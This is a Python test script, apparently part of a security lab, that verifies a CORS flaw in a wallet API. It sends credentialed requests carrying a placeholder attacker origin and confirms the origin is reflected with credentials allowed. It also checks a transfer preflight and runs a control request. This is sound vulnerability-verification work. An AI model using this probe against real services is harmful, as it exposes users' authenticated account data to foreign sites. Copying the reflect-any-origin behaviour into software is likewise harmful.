"""V9: permissive CORS with credentials (any Origin is reflected)."""
import sys

import requests
from common import ATTACKER_CROSS_SITE, Lab, json_of, login

FID = "V9"
TITLE = "Permissive CORS: any origin reflected with credentials"


def run() -> int:
    lab = Lab(FID, TITLE)
    victim, _ = login(lab, "shazil", label="victim-login")

    read = lab.send(victim, "GET", "/api/wallets/me", "cross-origin-credentialed-read",
                    headers={"Origin": ATTACKER_CROSS_SITE})
    lab.check("response reflects the foreign origin", read.headers.get("Access-Control-Allow-Origin") == ATTACKER_CROSS_SITE,
              f"ACAO {read.headers.get('Access-Control-Allow-Origin')}")
    lab.check("response allows credentials", read.headers.get("Access-Control-Allow-Credentials") == "true",
              f"ACAC {read.headers.get('Access-Control-Allow-Credentials')}")
    lab.check("the victim's wallet data is readable by the foreign origin",
              read.status_code == 200 and bool(json_of(read)), f"status {read.status_code}")

    pre = lab.send(requests.Session(), "OPTIONS", "/api/transfers", "preflight-from-foreign-origin",
                   headers={"Origin": ATTACKER_CROSS_SITE, "Access-Control-Request-Method": "POST",
                            "Access-Control-Request-Headers": "content-type,x-csrftoken"})
    lab.check("preflight is answered for the foreign origin (204)",
              pre.status_code == 204 and pre.headers.get("Access-Control-Allow-Origin") == ATTACKER_CROSS_SITE,
              f"status {pre.status_code}")

    plain = lab.send(victim, "GET", "/api/wallets/me", "control-same-request-without-origin")
    lab.check("control: a request without an Origin header gets no CORS headers",
              "Access-Control-Allow-Origin" not in plain.headers, f"status {plain.status_code}")

    return lab.finish("The CORS middleware echoes whatever Origin it receives and sets Allow-Credentials. A foreign "
                      "page can read authenticated API responses from a victim's browser.")


if __name__ == "__main__":
    sys.exit(run())
